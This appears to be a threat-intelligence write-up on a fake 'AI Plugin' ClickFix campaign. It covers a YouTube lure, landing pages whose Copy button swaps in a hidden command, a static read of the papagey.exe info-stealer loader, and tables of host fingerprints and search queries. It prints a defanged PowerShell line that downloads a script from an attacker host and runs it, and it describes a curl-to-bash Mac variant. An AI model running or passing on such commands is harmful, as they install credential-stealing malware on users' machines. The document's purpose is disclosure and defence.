# Fake "AI Plugin" Pages Copy a Hidden ClickFix Command That Installs an Info-Stealer on Windows

Category: infrastructure-setup-patterns  
Published: 2026-12-17  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-ai-plugin-clickfix

A YouTube video that promises free ChatGPT Plus sends viewers to a setup guide, and a public write-up of one infection says the path ends on a page that asks them to paste one short line into PowerShell or the Mac Terminal. The line shown on the page names `claude[.]com` and looks harmless, but the Copy button puts a different command on the clipboard, and that command downloads a script from another host and runs it. On Windows the script fetches and tries to start a program called papagey.exe, which our static read on an analysis machine judges to be a loader for an info-stealer.

## What the reader sees

The video is titled "How to Get ChatGPT Plus for FREE in 2026 (GPT-6.2 Astra + Full Guide)". It went up on YouTube on 2026-12-07 and was still public and playable when we read YouTube's record of it on 2026-12-12. Nothing we found shows who posted it, whether the channel's owner or anyone else. Its description offers a "setup guide" on `rekonise[.]com`, a site that hands over a link only after the visitor completes a set of steps. When our sandbox loaded that page, the steps asked for a subscription to the channel and a like and a comment on the video, and the link stayed hidden, so we did not see where it leads. A public GitHub repository named fake-ai-plugin-infostealer, a write-up of one person's infection that first pointed us to this campaign, says the description led to `plugin-share[.]net`.

![link unlock page asking for a subscription and a like before it shows the link](images/9696165011ba.png)

*The guide page behind the video\'s link\, as our sandbox loaded it on 2026\-12\-12\. We covered the user name\. Its counters are page events\, not infections\.*

The page at the end carries the title "AI Plugin" with the line "One plugin. Every AI." In December `plugin-share[.]net` and `my-pluginshare[.]net` served the same page byte for byte, and in November an earlier version sat on `share-plugins[.]com`. On 2026-12-12 our sandbox loaded `my-pluginshare[.]net`, which answered with the fake page and showed the command `&claude[.]com/plugin` next to a Copy button, while a Mac visitor is shown `echo claude[.]com/plugin`.

![fake ai plugin page with an install guide and a copy button](images/e90a8b0083fd.png)

*The fake page as our sandbox loaded it on 2026\-12\-12\. The command on screen looks harmless\, and the Copy button puts a different one on the clipboard\.*

The page takes the text for its Copy button from its own `/api/install` address, which holds one line to display and a different line to copy for each system, and for Windows the copied line is the one below.

```
irm dev-gitools[.]pro|&(gal -d *e-Ex*)
```

It downloads a script from `dev-gitools[.]pro` and runs it on the spot, and nothing in it mentions `claude[.]com`. For a Mac the copied text is a base64 string that decodes to a curl command, which fetches a script from `appload19[.]tools` and pipes it straight into bash. The November page on `share-plugins[.]com` copied lines of the same kind that pointed at `supportpromo[.]shop` for Windows and `getpkg0[.]tools` for the Mac.

## How the attack works

We loaded the actor's hosts from our sandbox on 2026-12-12 between 02:04 and 02:08 UTC. The sandbox is a virtual machine in which the script's call to start a program was logged by a stub and not carried out.

The Windows script on `dev-gitools[.]pro` was live and came over plain HTTP, 10,966 bytes long. Under the sandbox's stubs it downloaded a ZIP archive, unpacked a file called papagey.exe of 840,192 bytes and called Start-Process on it. The stub blocked that call, so papagey.exe never ran on our machine. We also fetched the archive on its own through the script's `/aiplug/` path and found 588,707 bytes holding that one file. A copy of the script that urlscan.io stored from a scan on 2026-12-07 is 10,954 bytes long, so the script we received was a different file.

The write-up describes a ZIP archive of 631,433 bytes that held a papagey.exe of 895,488 bytes. Our papagey.exe has the same name and different bytes, and we have not shown that the two were built from the same code.

We fetched the Mac script and read it without running it. It came back as 2,255 bytes and was byte for byte the copy that urlscan.io stored on 2026-12-07. It is a copy of an installer for a developer tool under a made-up name. The archive it names returned 404 for both the arm64 and the x64 build, so the script stops at that download, and further on it would also stop on a variable that is never set. We infer that this script is a decoy for visitors that are not a Mac, and we do not know what a real Mac receives. Public scans of the same host show bash scripts posing as installers named Korcore, Ranlink and Lomkit, the one we fetched among them, at paths shaped like GitHub release downloads.

## What the code does

We read papagey.exe (sha256 `bcb81eab0e6257d6b4b1e96ac961ed8017be94bd89766adf35eaceda12d2f274`) on a REMnux analysis machine and did not run it. The archive and the program there matched the copies from the sandbox.

The strings we decoded from it include the path of dllhost.exe, a standard Windows program, along with the Windows functions used to write code into another process and start it there. From those strings we infer that papagey.exe is a loader that starts dllhost.exe and injects a library into it. The order of those steps was not recovered, so the injection is our reading of the strings and was not seen happening.

We rebuilt the inner library from the program and judge it to be an info-stealer, with high confidence for that kind of malware, and our read names no family. Among the decoded strings is the server name `tech-nano-plugins[.]net` with port 443, next to the names of Windows web functions and the word POST. We infer that this is the server where stolen data goes, and we found no web path for it and did not contact it.

The write-up's author reports that sessions taken from their computer were used about four hours later to post fake crypto-casino ads. That is the author's own account, and we have not checked it.

## Infrastructure

The two December landing hosts were registered through the same registrar, Internet Domain Service BS, with `plugin-share[.]net` on 2026-12-03 and `my-pluginshare[.]net` on 2026-12-07. RDAP gives 16:55 UTC for the second one, about 55 minutes after the video went up, so we infer that it probably was not where the guide's link led when the video went up. A public scan of `my-pluginshare[.]net` on 2026-12-08 carried a tracking tag in its address whose value resembles the channel's name and does not match it. The November host `share-plugins[.]com` was registered through NameSilo on 2026-11-13, and by 2026-12-12 `plugin-share[.]net` no longer resolved while `share-plugins[.]com` answered with a 522 error.

When we looked again on 2026-12-17 with DNS and RDAP only, all three landing hosts resolved, `plugin-share[.]net` among them, and RDAP showed that `tech-nano-plugins[.]net` was registered on 2026-12-04 through SGADDRESS PTE. LTD. RDAP returned no record that day for the `.pro` and `.tools` hosts, so the picture leaves them out.

![terminal table of addresses registration days and registrars](images/90ea414e4844.png)

*DNS and RDAP on 2026\-12\-17 for the three landing hosts and the server name decoded from papagey\.exe\. None of the hosts was contacted\.*

On the Windows side, `dev-gitools[.]pro` was registered through Eranet on 2026-12-03, the same day as `plugin-share[.]net`. A third Windows host, `plugin-tool[.]pro`, was registered through Eranet on 2026-11-30 and appears in public scans of `/aiplug/` paths on 2026-12-01, and its name servers now read as domain-suspended. The November Windows host `supportpromo[.]shop` dates from 2025-11-23 at REG.RU, and its name servers now read as expired.

On the Mac side, `appload19[.]tools` was registered through Dynadot on 2026-11-30, and `getpkg0[.]tools` through Dynadot on 2026-11-08. The second one is on hold at the registry and has no name servers.

The front page of `appload19[.]tools` is an empty HTML page of 179 bytes, and public urlscan.io scans show the identical page on four hosts of [case 18](../windows-defender-cc-lure-repos/), namely `fastpkg64[.]cc`, `pkgload2[.]tools`, `quickrun31[.]cc` and `appget29[.]tools`. A byte match on an empty page is weak evidence. We infer, and have not shown, that the two campaigns use the same delivery back end, whether run by one group or offered as a service to several.

### Fingerprints

| host | fingerprint | value | source |
| --- | --- | --- | --- |
| appload19[.]tools | address and country | 188[.]114[.]97[.]3 not available | urlscan 2026-12-15 |
| appload19[.]tools | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-12-15 |
| appload19[.]tools | server header | cloudflare | urlscan 2026-12-15 |
| appload19[.]tools | page title | not available | urlscan 2026-12-15 |
| appload19[.]tools | HTTP status | 200 | urlscan 2026-12-15 |
| appload19[.]tools | PTR | not available | urlscan 2026-12-15 |
| appload19[.]tools | TLS issuer and valid from | YE2 2026-11-30 | urlscan 2026-12-15 |
| appload19[.]tools | certificate hash | not available from this source | urlscan 2026-12-15 |
| appload19[.]tools | SHA-256 of the main document | 109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 | urlscan 2026-12-15 |
| appload19[.]tools | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-12-15 |
| appload19[.]tools | registration | not available: the registry did not answer | - |
| appload19[.]tools | JARM | not collected (needs a connection to the host) | - |
| dev-gitools[.]pro | address and country | 188[.]114[.]97[.]3 not available | urlscan 2026-12-15 |
| dev-gitools[.]pro | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-12-15 |
| dev-gitools[.]pro | server header | cloudflare | urlscan 2026-12-15 |
| dev-gitools[.]pro | page title | dev-gitools[.]pro &#124; 522&#58; Connection timed out | urlscan 2026-12-15 |
| dev-gitools[.]pro | HTTP status | 522 | urlscan 2026-12-15 |
| dev-gitools[.]pro | PTR | not available | urlscan 2026-12-15 |
| dev-gitools[.]pro | TLS issuer and valid from | YE1 2026-12-03 | urlscan 2026-12-15 |
| dev-gitools[.]pro | certificate hash | not available from this source | urlscan 2026-12-15 |
| dev-gitools[.]pro | SHA-256 of the main document | 53cd38fe19a3a5faf4c30ebbde2aa4888ebdbc422f8c3c967dd7be6e690a07ec | urlscan 2026-12-15 |
| dev-gitools[.]pro | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-12-15 |
| dev-gitools[.]pro | registration | not available: the registry did not answer | - |
| dev-gitools[.]pro | JARM | not collected (needs a connection to the host) | - |
| getpkg0[.]tools | address and country | 104[.]21[.]13[.]58 not available | urlscan 2026-12-02 |
| getpkg0[.]tools | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-12-02 |
| getpkg0[.]tools | server header | cloudflare | urlscan 2026-12-02 |
| getpkg0[.]tools | page title | Suspected Phishing &#124; Cloudflare | urlscan 2026-12-02 |
| getpkg0[.]tools | HTTP status | 403 | urlscan 2026-12-02 |
| getpkg0[.]tools | PTR | not available | urlscan 2026-12-02 |
| getpkg0[.]tools | TLS issuer and valid from | YE2 2026-11-08 | urlscan 2026-12-02 |
| getpkg0[.]tools | certificate hash | not available from this source | urlscan 2026-12-02 |
| getpkg0[.]tools | SHA-256 of the main document | 158113d2d1dae7066c993502e9728184743af23b4680872f5d569f18baff8fa2 | urlscan 2026-12-02 |
| getpkg0[.]tools | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-12-02 |
| getpkg0[.]tools | registration | not available: the registry did not answer | - |
| getpkg0[.]tools | JARM | not collected (needs a connection to the host) | - |
| my-pluginshare[.]net | address and country | 104[.]21[.]57[.]194 not available | urlscan 2026-12-08 |
| my-pluginshare[.]net | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-12-08 |
| my-pluginshare[.]net | server header | cloudflare | urlscan 2026-12-08 |
| my-pluginshare[.]net | page title | AI Plugin &#92;u2014 One plugin. Every AI. | urlscan 2026-12-08 |
| my-pluginshare[.]net | HTTP status | 200 | urlscan 2026-12-08 |
| my-pluginshare[.]net | PTR | not available | urlscan 2026-12-08 |
| my-pluginshare[.]net | TLS issuer and valid from | YE2 2026-12-07 | urlscan 2026-12-08 |
| my-pluginshare[.]net | certificate hash | not available from this source | urlscan 2026-12-08 |
| my-pluginshare[.]net | SHA-256 of the main document | 1b7ffa5bbd3755c08ab65f53b25b80f47d6fa12c9db5a3c7e403e5222931935c | urlscan 2026-12-08 |
| my-pluginshare[.]net | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-12-08 |
| my-pluginshare[.]net | registration day and registrar | 2026-12-07 Internet Domain Service BS Corp | rdap 2026-12-17 |
| my-pluginshare[.]net | status words | client transfer prohibited | rdap 2026-12-17 |
| my-pluginshare[.]net | name servers | george[.]ns[.]cloudflare[.]com, joan[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| my-pluginshare[.]net | JARM | not collected (needs a connection to the host) | - |
| plugin-share[.]net | address and country | 172[.]67[.]209[.]175 not available | urlscan 2026-12-11 |
| plugin-share[.]net | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-12-11 |
| plugin-share[.]net | server header | cloudflare | urlscan 2026-12-11 |
| plugin-share[.]net | page title | AI Plugin &#92;u2014 One plugin. Every AI. | urlscan 2026-12-11 |
| plugin-share[.]net | HTTP status | 200 | urlscan 2026-12-11 |
| plugin-share[.]net | PTR | not available | urlscan 2026-12-11 |
| plugin-share[.]net | TLS issuer and valid from | YE2 2026-12-03 | urlscan 2026-12-11 |
| plugin-share[.]net | certificate hash | not available from this source | urlscan 2026-12-11 |
| plugin-share[.]net | SHA-256 of the main document | 1b7ffa5bbd3755c08ab65f53b25b80f47d6fa12c9db5a3c7e403e5222931935c | urlscan 2026-12-11 |
| plugin-share[.]net | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-12-11 |
| plugin-share[.]net | registration day and registrar | 2026-12-03 Internet Domain Service BS Corp | rdap 2026-12-17 |
| plugin-share[.]net | status words | client transfer prohibited | rdap 2026-12-17 |
| plugin-share[.]net | name servers | george[.]ns[.]cloudflare[.]com, joan[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| plugin-share[.]net | JARM | not collected (needs a connection to the host) | - |
| plugin-tool[.]pro | address and country | 172[.]67[.]188[.]61 not available | urlscan 2026-12-01 |
| plugin-tool[.]pro | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-12-01 |
| plugin-tool[.]pro | server header | cloudflare | urlscan 2026-12-01 |
| plugin-tool[.]pro | page title | plugin-tool[.]pro &#124; 522&#58; Connection timed out | urlscan 2026-12-01 |
| plugin-tool[.]pro | HTTP status | 522 | urlscan 2026-12-01 |
| plugin-tool[.]pro | PTR | not available | urlscan 2026-12-01 |
| plugin-tool[.]pro | TLS issuer and valid from | YE1 2026-11-30 | urlscan 2026-12-01 |
| plugin-tool[.]pro | certificate hash | not available from this source | urlscan 2026-12-01 |
| plugin-tool[.]pro | SHA-256 of the main document | 73df9657d35b731f7b8b9db711db147871400a3476d53111bbb791dd2fe5134d | urlscan 2026-12-01 |
| plugin-tool[.]pro | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-12-01 |
| plugin-tool[.]pro | registration | not available: the registry did not answer | - |
| plugin-tool[.]pro | JARM | not collected (needs a connection to the host) | - |
| share-plugins[.]com | address and country | 2606&#58;4700&#58;3031&#58;&#58;6815&#58;403 not available | urlscan 2026-11-18 |
| share-plugins[.]com | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-18 |
| share-plugins[.]com | server header | cloudflare | urlscan 2026-11-18 |
| share-plugins[.]com | page title | AI Plugin &#92;u2014 One plugin. Every AI. | urlscan 2026-11-18 |
| share-plugins[.]com | HTTP status | 200 | urlscan 2026-11-18 |
| share-plugins[.]com | PTR | not available | urlscan 2026-11-18 |
| share-plugins[.]com | TLS issuer and valid from | YE1 2026-11-13 | urlscan 2026-11-18 |
| share-plugins[.]com | certificate hash | not available from this source | urlscan 2026-11-18 |
| share-plugins[.]com | SHA-256 of the main document | db0562ea069a759463041da330ca7080e016a6416476e2fc3fce79e353dc1702 | urlscan 2026-11-18 |
| share-plugins[.]com | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-18 |
| share-plugins[.]com | registration day and registrar | 2026-11-13 NameSilo, LLC | rdap 2026-12-17 |
| share-plugins[.]com | status words | client transfer prohibited | rdap 2026-12-17 |
| share-plugins[.]com | name servers | ivan[.]ns[.]cloudflare[.]com, kay[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| share-plugins[.]com | JARM | not collected (needs a connection to the host) | - |
| supportpromo[.]shop | address and country | 188[.]114[.]97[.]3 not available | urlscan 2026-11-25 |
| supportpromo[.]shop | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-11-25 |
| supportpromo[.]shop | server header | cloudflare | urlscan 2026-11-25 |
| supportpromo[.]shop | page title | not available | urlscan 2026-11-25 |
| supportpromo[.]shop | HTTP status | 200 | urlscan 2026-11-25 |
| supportpromo[.]shop | PTR | not available | urlscan 2026-11-25 |
| supportpromo[.]shop | TLS issuer and valid from | WE1 2026-11-13 | urlscan 2026-11-25 |
| supportpromo[.]shop | certificate hash | not available from this source | urlscan 2026-11-25 |
| supportpromo[.]shop | SHA-256 of the main document | 742cfc50af5b1bf955e67fa07536e202c5ca1782832127c2ca683d2162e313be | urlscan 2026-11-25 |
| supportpromo[.]shop | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-25 |
| supportpromo[.]shop | registration day and registrar | 2025-11-23 Registrar of domain names REG[.]RU | rdap 2026-12-17 |
| supportpromo[.]shop | status words | client transfer prohibited | rdap 2026-12-17 |
| supportpromo[.]shop | name servers | ns1[.]expired[.]reg[.]ru, ns2[.]expired[.]reg[.]ru | rdap 2026-12-17 |
| supportpromo[.]shop | JARM | not collected (needs a connection to the host) | - |
| tech-nano-plugins[.]net | address and country | 172[.]67[.]172[.]215 not available | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | AS number and name | AS13335 CLOUDFLARENET - Cloudflare, Inc., US | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | server header | cloudflare | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | page title | tech-nano-plugins[.]net &#124; 520&#58; Web server is returning an unknown error | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | HTTP status | 520 | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | PTR | not available | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | TLS issuer and valid from | YE1 2026-12-04 | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | certificate hash | not available from this source | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | SHA-256 of the main document | ab90479bda9871cbbbf23dd02562b8b9dcefc765d3ca142ec90b5f3bfe0edaca | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-12-16 |
| tech-nano-plugins[.]net | registration day and registrar | 2026-12-04 SGADDRESS PTE. LTD. | rdap 2026-12-17 |
| tech-nano-plugins[.]net | status words | active | rdap 2026-12-17 |
| tech-nano-plugins[.]net | name servers | nina[.]ns[.]cloudflare[.]com, ram[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| tech-nano-plugins[.]net | JARM | not collected (needs a connection to the host) | - |

Ready strings for other services (not run here):

| host | fingerprint | service | query |
| --- | --- | --- | --- |
| appload19[.]tools | address and country | Shodan | no documented query |
| appload19[.]tools | address and country | Censys | no documented query |
| appload19[.]tools | AS number and name | Shodan | no documented query |
| appload19[.]tools | AS number and name | Censys | no documented query |
| appload19[.]tools | server header | Shodan | no documented query |
| appload19[.]tools | server header | Censys | no documented query |
| appload19[.]tools | page title | Shodan | not available |
| appload19[.]tools | page title | Censys | not available |
| appload19[.]tools | HTTP status | Shodan | http.status:200 |
| appload19[.]tools | HTTP status | Censys | no documented query |
| appload19[.]tools | PTR | Shodan | no documented query |
| appload19[.]tools | PTR | Censys | no documented query |
| appload19[.]tools | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| appload19[.]tools | TLS issuer and valid from | Censys | no documented query |
| appload19[.]tools | certificate hash | Shodan | not available from this source |
| appload19[.]tools | certificate hash | Censys | not available from this source |
| appload19[.]tools | SHA-256 of the main document | Shodan | not available from this source |
| appload19[.]tools | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 |
| appload19[.]tools | favicon SHA-256 and Shodan form | Shodan | not available |
| appload19[.]tools | favicon SHA-256 and Shodan form | Censys | not available |
| appload19[.]tools | registration and name servers | Shodan | no documented query |
| appload19[.]tools | registration and name servers | Censys | no documented query |
| appload19[.]tools | JARM | Shodan | not collected (needs a connection to the host) |
| appload19[.]tools | JARM | Censys | not collected (needs a connection to the host) |
| dev-gitools[.]pro | address and country | Shodan | no documented query |
| dev-gitools[.]pro | address and country | Censys | no documented query |
| dev-gitools[.]pro | AS number and name | Shodan | no documented query |
| dev-gitools[.]pro | AS number and name | Censys | no documented query |
| dev-gitools[.]pro | server header | Shodan | no documented query |
| dev-gitools[.]pro | server header | Censys | no documented query |
| dev-gitools[.]pro | page title | Shodan | no query (text cut, escaped or with a host name) |
| dev-gitools[.]pro | page title | Censys | no query (text cut, escaped or with a host name) |
| dev-gitools[.]pro | HTTP status | Shodan | http.status:522 |
| dev-gitools[.]pro | HTTP status | Censys | no documented query |
| dev-gitools[.]pro | PTR | Shodan | no documented query |
| dev-gitools[.]pro | PTR | Censys | no documented query |
| dev-gitools[.]pro | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| dev-gitools[.]pro | TLS issuer and valid from | Censys | no documented query |
| dev-gitools[.]pro | certificate hash | Shodan | not available from this source |
| dev-gitools[.]pro | certificate hash | Censys | not available from this source |
| dev-gitools[.]pro | SHA-256 of the main document | Shodan | not available from this source |
| dev-gitools[.]pro | SHA-256 of the main document | Censys | not usable (error page) |
| dev-gitools[.]pro | favicon SHA-256 and Shodan form | Shodan | not available |
| dev-gitools[.]pro | favicon SHA-256 and Shodan form | Censys | not available |
| dev-gitools[.]pro | registration and name servers | Shodan | no documented query |
| dev-gitools[.]pro | registration and name servers | Censys | no documented query |
| dev-gitools[.]pro | JARM | Shodan | not collected (needs a connection to the host) |
| dev-gitools[.]pro | JARM | Censys | not collected (needs a connection to the host) |
| getpkg0[.]tools | address and country | Shodan | no documented query |
| getpkg0[.]tools | address and country | Censys | no documented query |
| getpkg0[.]tools | AS number and name | Shodan | no documented query |
| getpkg0[.]tools | AS number and name | Censys | no documented query |
| getpkg0[.]tools | server header | Shodan | no documented query |
| getpkg0[.]tools | server header | Censys | no documented query |
| getpkg0[.]tools | page title | Shodan | http.title:&#34;Suspected Phishing &#124; Cloudflare&#34; |
| getpkg0[.]tools | page title | Censys | host.services.endpoints.http.html_title:&#34;Suspected Phishing &#124; Cloudflare&#34; |
| getpkg0[.]tools | HTTP status | Shodan | http.status:403 |
| getpkg0[.]tools | HTTP status | Censys | no documented query |
| getpkg0[.]tools | PTR | Shodan | no documented query |
| getpkg0[.]tools | PTR | Censys | no documented query |
| getpkg0[.]tools | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| getpkg0[.]tools | TLS issuer and valid from | Censys | no documented query |
| getpkg0[.]tools | certificate hash | Shodan | not available from this source |
| getpkg0[.]tools | certificate hash | Censys | not available from this source |
| getpkg0[.]tools | SHA-256 of the main document | Shodan | not available from this source |
| getpkg0[.]tools | SHA-256 of the main document | Censys | not usable (error page) |
| getpkg0[.]tools | favicon SHA-256 and Shodan form | Shodan | not available |
| getpkg0[.]tools | favicon SHA-256 and Shodan form | Censys | not available |
| getpkg0[.]tools | registration and name servers | Shodan | no documented query |
| getpkg0[.]tools | registration and name servers | Censys | no documented query |
| getpkg0[.]tools | JARM | Shodan | not collected (needs a connection to the host) |
| getpkg0[.]tools | JARM | Censys | not collected (needs a connection to the host) |
| my-pluginshare[.]net | address and country | Shodan | no documented query |
| my-pluginshare[.]net | address and country | Censys | no documented query |
| my-pluginshare[.]net | AS number and name | Shodan | no documented query |
| my-pluginshare[.]net | AS number and name | Censys | no documented query |
| my-pluginshare[.]net | server header | Shodan | no documented query |
| my-pluginshare[.]net | server header | Censys | no documented query |
| my-pluginshare[.]net | page title | Shodan | no query (text cut, escaped or with a host name) |
| my-pluginshare[.]net | page title | Censys | no query (text cut, escaped or with a host name) |
| my-pluginshare[.]net | HTTP status | Shodan | http.status:200 |
| my-pluginshare[.]net | HTTP status | Censys | no documented query |
| my-pluginshare[.]net | PTR | Shodan | no documented query |
| my-pluginshare[.]net | PTR | Censys | no documented query |
| my-pluginshare[.]net | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| my-pluginshare[.]net | TLS issuer and valid from | Censys | no documented query |
| my-pluginshare[.]net | certificate hash | Shodan | not available from this source |
| my-pluginshare[.]net | certificate hash | Censys | not available from this source |
| my-pluginshare[.]net | SHA-256 of the main document | Shodan | not available from this source |
| my-pluginshare[.]net | SHA-256 of the main document | Censys | not usable (body over 64 kB) |
| my-pluginshare[.]net | favicon SHA-256 and Shodan form | Shodan | not available |
| my-pluginshare[.]net | favicon SHA-256 and Shodan form | Censys | not available |
| my-pluginshare[.]net | registration and name servers | Shodan | no documented query |
| my-pluginshare[.]net | registration and name servers | Censys | no documented query |
| my-pluginshare[.]net | JARM | Shodan | not collected (needs a connection to the host) |
| my-pluginshare[.]net | JARM | Censys | not collected (needs a connection to the host) |
| plugin-share[.]net | address and country | Shodan | no documented query |
| plugin-share[.]net | address and country | Censys | no documented query |
| plugin-share[.]net | AS number and name | Shodan | no documented query |
| plugin-share[.]net | AS number and name | Censys | no documented query |
| plugin-share[.]net | server header | Shodan | no documented query |
| plugin-share[.]net | server header | Censys | no documented query |
| plugin-share[.]net | page title | Shodan | no query (text cut, escaped or with a host name) |
| plugin-share[.]net | page title | Censys | no query (text cut, escaped or with a host name) |
| plugin-share[.]net | HTTP status | Shodan | http.status:200 |
| plugin-share[.]net | HTTP status | Censys | no documented query |
| plugin-share[.]net | PTR | Shodan | no documented query |
| plugin-share[.]net | PTR | Censys | no documented query |
| plugin-share[.]net | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| plugin-share[.]net | TLS issuer and valid from | Censys | no documented query |
| plugin-share[.]net | certificate hash | Shodan | not available from this source |
| plugin-share[.]net | certificate hash | Censys | not available from this source |
| plugin-share[.]net | SHA-256 of the main document | Shodan | not available from this source |
| plugin-share[.]net | SHA-256 of the main document | Censys | not usable (body over 64 kB) |
| plugin-share[.]net | favicon SHA-256 and Shodan form | Shodan | not available |
| plugin-share[.]net | favicon SHA-256 and Shodan form | Censys | not available |
| plugin-share[.]net | registration and name servers | Shodan | no documented query |
| plugin-share[.]net | registration and name servers | Censys | no documented query |
| plugin-share[.]net | JARM | Shodan | not collected (needs a connection to the host) |
| plugin-share[.]net | JARM | Censys | not collected (needs a connection to the host) |
| plugin-tool[.]pro | address and country | Shodan | no documented query |
| plugin-tool[.]pro | address and country | Censys | no documented query |
| plugin-tool[.]pro | AS number and name | Shodan | no documented query |
| plugin-tool[.]pro | AS number and name | Censys | no documented query |
| plugin-tool[.]pro | server header | Shodan | no documented query |
| plugin-tool[.]pro | server header | Censys | no documented query |
| plugin-tool[.]pro | page title | Shodan | no query (text cut, escaped or with a host name) |
| plugin-tool[.]pro | page title | Censys | no query (text cut, escaped or with a host name) |
| plugin-tool[.]pro | HTTP status | Shodan | http.status:522 |
| plugin-tool[.]pro | HTTP status | Censys | no documented query |
| plugin-tool[.]pro | PTR | Shodan | no documented query |
| plugin-tool[.]pro | PTR | Censys | no documented query |
| plugin-tool[.]pro | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| plugin-tool[.]pro | TLS issuer and valid from | Censys | no documented query |
| plugin-tool[.]pro | certificate hash | Shodan | not available from this source |
| plugin-tool[.]pro | certificate hash | Censys | not available from this source |
| plugin-tool[.]pro | SHA-256 of the main document | Shodan | not available from this source |
| plugin-tool[.]pro | SHA-256 of the main document | Censys | not usable (error page) |
| plugin-tool[.]pro | favicon SHA-256 and Shodan form | Shodan | not available |
| plugin-tool[.]pro | favicon SHA-256 and Shodan form | Censys | not available |
| plugin-tool[.]pro | registration and name servers | Shodan | no documented query |
| plugin-tool[.]pro | registration and name servers | Censys | no documented query |
| plugin-tool[.]pro | JARM | Shodan | not collected (needs a connection to the host) |
| plugin-tool[.]pro | JARM | Censys | not collected (needs a connection to the host) |
| share-plugins[.]com | address and country | Shodan | no documented query |
| share-plugins[.]com | address and country | Censys | no documented query |
| share-plugins[.]com | AS number and name | Shodan | no documented query |
| share-plugins[.]com | AS number and name | Censys | no documented query |
| share-plugins[.]com | server header | Shodan | no documented query |
| share-plugins[.]com | server header | Censys | no documented query |
| share-plugins[.]com | page title | Shodan | no query (text cut, escaped or with a host name) |
| share-plugins[.]com | page title | Censys | no query (text cut, escaped or with a host name) |
| share-plugins[.]com | HTTP status | Shodan | http.status:200 |
| share-plugins[.]com | HTTP status | Censys | no documented query |
| share-plugins[.]com | PTR | Shodan | no documented query |
| share-plugins[.]com | PTR | Censys | no documented query |
| share-plugins[.]com | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| share-plugins[.]com | TLS issuer and valid from | Censys | no documented query |
| share-plugins[.]com | certificate hash | Shodan | not available from this source |
| share-plugins[.]com | certificate hash | Censys | not available from this source |
| share-plugins[.]com | SHA-256 of the main document | Shodan | not available from this source |
| share-plugins[.]com | SHA-256 of the main document | Censys | not usable (body over 64 kB) |
| share-plugins[.]com | favicon SHA-256 and Shodan form | Shodan | not available |
| share-plugins[.]com | favicon SHA-256 and Shodan form | Censys | not available |
| share-plugins[.]com | registration and name servers | Shodan | no documented query |
| share-plugins[.]com | registration and name servers | Censys | no documented query |
| share-plugins[.]com | JARM | Shodan | not collected (needs a connection to the host) |
| share-plugins[.]com | JARM | Censys | not collected (needs a connection to the host) |
| supportpromo[.]shop | address and country | Shodan | no documented query |
| supportpromo[.]shop | address and country | Censys | no documented query |
| supportpromo[.]shop | AS number and name | Shodan | no documented query |
| supportpromo[.]shop | AS number and name | Censys | no documented query |
| supportpromo[.]shop | server header | Shodan | no documented query |
| supportpromo[.]shop | server header | Censys | no documented query |
| supportpromo[.]shop | page title | Shodan | not available |
| supportpromo[.]shop | page title | Censys | not available |
| supportpromo[.]shop | HTTP status | Shodan | http.status:200 |
| supportpromo[.]shop | HTTP status | Censys | no documented query |
| supportpromo[.]shop | PTR | Shodan | no documented query |
| supportpromo[.]shop | PTR | Censys | no documented query |
| supportpromo[.]shop | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;WE1&#34; |
| supportpromo[.]shop | TLS issuer and valid from | Censys | no documented query |
| supportpromo[.]shop | certificate hash | Shodan | not available from this source |
| supportpromo[.]shop | certificate hash | Censys | not available from this source |
| supportpromo[.]shop | SHA-256 of the main document | Shodan | not available from this source |
| supportpromo[.]shop | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:742cfc50af5b1bf955e67fa07536e202c5ca1782832127c2ca683d2162e313be |
| supportpromo[.]shop | favicon SHA-256 and Shodan form | Shodan | not available |
| supportpromo[.]shop | favicon SHA-256 and Shodan form | Censys | not available |
| supportpromo[.]shop | registration and name servers | Shodan | no documented query |
